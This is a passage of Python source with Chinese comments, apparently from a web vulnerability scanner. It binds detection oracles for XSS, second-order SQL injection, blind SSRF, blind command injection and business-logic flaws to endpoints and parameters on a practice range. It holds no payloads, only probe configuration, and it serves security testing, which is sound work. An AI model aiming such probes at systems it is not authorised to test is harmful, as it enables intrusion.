#: 结构说明（**这是唯一允许出现具体靶场路径的地方**）：
#:   kind      —— oracle 类型（必须与该 spec 的 detect.type 一致，否则不选型）
#:   anchors   —— 扁平锚点键值（键名用 `a.b` 表示嵌套位置，见 _ORACLE_ANCHOR_SHAPES）
#: 之所以键名用点号而不是嵌套字典：让"哪些键是靶场绑定"在一行里可穷举，
#: 编译器/守卫都能直接把键集与 _ORACLE_ANCHOR_SHAPES 对账。
_ORACLE_ANCHOR_CANDIDATES: Dict[str, Dict] = {
    "stored_xss": {
        "kind": "flow",
        "anchors": {
            "flow.write.path": "/guestbook",
            "flow.write.param": "msg",
            "flow.read.path": "/guestbook/list",
            "flow.assert.mode": "unescaped_reflect",
        },
    },
    "second_order_sqli": {
        "kind": "flow",
        "anchors": {
            "flow.write.path": "/notes",
            "flow.write.param": "note",
            "flow.read.path": "/notes/search",
            "flow.assert.mode": "regex",
        },
    },
    "dom_xss": {
        "kind": "dom_xss",
        "anchors": {"path": "/dom-xss", "inject": "hash"},
    },
    "biz_negative_amount": {
        "kind": "biz_logic",
        "anchors": {"logic.mode": "violation",
                    # /order/create 是 8791 的 GET query 形态（price 原样回显）；
                    # /api/order 是 8090 的 GET query 形态；/logic/vuln/charge 是 8092。
                    # 同一个 /api/order 在 8791 上只读 JSON body（query/form 全无效），
                    # 所以下面额外给一条 json 模板，按 path 门控、只对 8791 那条生效。
                    "logic.path": ["/api/order", "/logic/vuln/charge", "/order/create"],
                    "logic.param": ["price", "amt"],
                    "logic.json": {"path": "/api/order",
                                   "template": {"total": "{value}",
                                                "items": [{"price": "{value}"}]}},
                    # 客户端金额采信判据用的键名（服务端把提交值原样回显即可疑）
                    "logic.echo_keys": ["price", "total", "amount", "amt"]},
    },
    "biz_coupon_reuse": {
        "kind": "biz_logic",
        "anchors": {"logic.mode": "repeatable",
                    "logic.path": ["/api/coupon", "/logic/vuln/coupon", "/coupon/claim"],
                    # 按位对应：coupon_id↔PROBE（8791 /coupon/claim），code↔SAVE10（8090/8092）
                    "logic.param": ["coupon_id", "code"],
                    "logic.value": ["PROBE", "SAVE10"]},
    },
    "biz_state_bypass": {
        "kind": "biz_logic",
        "anchors": {"logic.mode": "repeatable", "logic.path": "/logic/vuln/pay",
                    "logic.param": "oid", "logic.value": "1"},
    },
    "biz_reset_token_bypass": {
        "kind": "biz_logic",
        "anchors": {"logic.mode": "violation", "logic.path": "/logic/vuln/reset",
                    "logic.param": ["token", "user"]},
    },
    "blind_ssrf": {
        "kind": "oob",
        "anchors": {"path": "/ssrf-blind"},
    },
    "cmd_blind": {
        "kind": "oob",
        "anchors": {"path": "/cmdi-blind"},
    },
}


def _anchor_paths(spec_id: str, detect_type: str) -> List[str]:
    """第 1 段：按 **spec 类型** 查候选表，返回该 id 的锚点键清单（未登记返回空）。

    刻意收两个入参并**交叉校验** kind：只有"类型对得上"才算选型成功。
    只按 id 查会让"把 dom_xss 的锚点塞进 flow spec"这类错配静默生效 ——
    类型校验是这张表唯一的自我保护。
    """
    cand = _ORACLE_ANCHOR_CANDIDATES.get(spec_id) or {}
    if not cand:
        return []
    if str(cand.get("kind") or "") != str(detect_type or ""):
        return []
    return sorted((cand.get("anchors") or {}).keys())


def _set_by_path(target: Dict, dotted: str, value) -> None:
    """按 `a.b` 把 value 写进嵌套 dict（逐层建 dict，不覆盖兄弟键）。"""
    parts = dotted.split(".")
    cur = target
    for p in parts[:-1]:
        nxt = cur.get(p)
        if not isinstance(nxt, dict):
            nxt = {}
            cur[p] = nxt
        cur = nxt
    cur[parts[-1]] = value


def _get_by_path(target: Dict, dotted: str, default=None):
    cur = target
    for p in dotted.split("."):
        if not isinstance(cur, dict) or p not in cur:
            return default
        cur = cur[p]
    return cur


def _resolve_oracle_extra(spec_id: str, detect_type: str,
                          anchor: Optional[Dict] = None) -> Optional[Dict]:
    """第 2 段：按 spec 的 id + 类型**选型并回填**，产出完整 extra（or None）。

    返回 None 表示"该 spec 不是锚点型 oracle"（调用方据此保持原样，不硬塞空 dict）。
    回填顺序 = 候选表里键的书写顺序 → 产出的 dict 键序与单段式一致（逐字节等价的前提）。

    `anchor` 是**逃逸口**：允许调用方传入自定义锚点（换靶场时用），
    缺键直接 None 返回，绝不用默认值糊弄 —— 一个猜出来的 /api/order
    会让这条 oracle 在别人靶场上静默跑错端点。
    """
    cand = _ORACLE_ANCHOR_CANDIDATES.get(spec_id) or {}
    if not cand or str(cand.get("kind") or "") != str(detect_type or ""):
        # 未登记：若调用方给了 anchor 也不编结构（没有 candidate 就没有形状）
        return None
    chosen = cand.get("anchors") or {}
    if anchor is not None:
        # 显式覆盖：必须把该类型的全部锚点键给齐
        if any(k not in anchor for k in chosen):
            return None
        chosen = {k: anchor[k] for k in chosen}

    extra: Dict = {}
    for dotted, val in chosen.items():
        _set_by_path(extra, dotted, val)
    # 嵌套字段里的**判据**（patterns 等）不属于锚点，仍由声明本体持有；
    # 这里只回填靶场绑定，判据的合并由 _merge_oracle_anchor 完成。
    return extra


def _merge_oracle_anchor(extra: Dict, filled: Dict) -> Dict:
    """把回填出来的锚点**合并进**声明里的 extra（判据键保留，锚点键以候选表为准）。

    为什么是合并而不是替换：`assert.patterns` / `violation.patterns` /
    `success_patterns` 是**判据**（属于声明本体），只有 path/param/mode/value
    是**靶场绑定**。替换会把判据丢掉 ⇒ 流型 oracle 变成无判据的空壳。

    键序规则：**先按候选表（filled）的顺序铺，再把声明里多出来的判据键追加在后**。
    这条规则不是审美 —— 单段式原文的书写顺序恰好就是"锚点在前、判据在后"
    （如 biz_negative_amount 的 mode/path/param 在 violation 之前），
    所以这条规则能让两段式的产物与原文**逐字节同序**（守卫按 repr 逐字节比对）。
    """
    def _merge(d_filled: Dict, d_extra: Dict) -> Dict:
        out: Dict = {}
        for k, v in (d_filled or {}).items():
            if isinstance(v, dict):
                sub_extra = (d_extra or {}).get(k)
                out[k] = _merge(v, sub_extra if isinstance(sub_extra, dict) else {})
            else:
                out[k] = v
        for k, v in (d_extra or {}).items():
            if k in out:
                continue
            out[k] = dict(v) if isinstance(v, dict) else v
        return out

    return _merge(filled or {}, extra or {})


def _apply_two_stage_oracles() -> int:
    """把 _BUILTIN 里的锚点型 oracle 就地升级成两段式；返回**卖出**的代码。"""
    n = 0
    for spec in _BUILTIN:
        sid = str(spec.get("id") or "")
        det = spec.get("detect")
        if not isinstance(det, dict):
            continue
        dtype = str(det.get("type") or "")
        filled = _resolve_oracle_extra(sid, dtype)
        if filled is None:
            continue
        det["extra"] = _merge_oracle_anchor(det.get("extra") or {}, filled)
        n += 1
    return n


_BUILTIN_ANCHOR_SHAPES = _ORACLE_ANCHOR_SHAPES  # 供守卫对账

# P3-4：锚点两段式**接线**（声明构建前完成回填）。
# 放在外部签名注入之后、BUILTIN_SPECS 之前：外部注入只改 patterns/signatures
# （判据），不碰 extra（锚点），两者顺序不冲突，但必须先回填再 from_dict —— 
# 否则 spec 拿到的是只有判据、没有靶场绑定的空 extra（流型 oracle 直接静默失效）。
_ORACLE_ANCHORS_APPLIED = _apply_two_stage_oracles()


BUILTIN_SPECS: Tuple = tuple(from_dict(d) for d in _BUILTIN)


def iter_specs(enabled_only: bool = True):
    for s in BUILTIN_SPECS:
        if enabled_only and not s.enabled:
            continue
        yield s


def get_spec(spec_id: str) -> Optional[object]:
    for s in BUILTIN_SPECS:
        if s.id == spec_id:
            return s
    return None


__all__ = ["BUILTIN_SPECS", "get_spec", "iter_specs"]
